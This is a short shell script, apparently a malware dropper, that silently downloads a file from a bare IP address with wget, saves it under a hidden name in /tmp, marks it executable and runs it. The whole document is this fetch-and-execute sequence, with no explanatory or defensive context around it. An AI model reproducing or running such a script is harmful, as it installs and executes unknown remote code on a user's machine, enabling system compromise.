#!/bin/sh
binary=/tmp/.worker
wget -q http://45.77.12.9/agent -O "$binary"
chmod 755 "$binary" && "$binary"
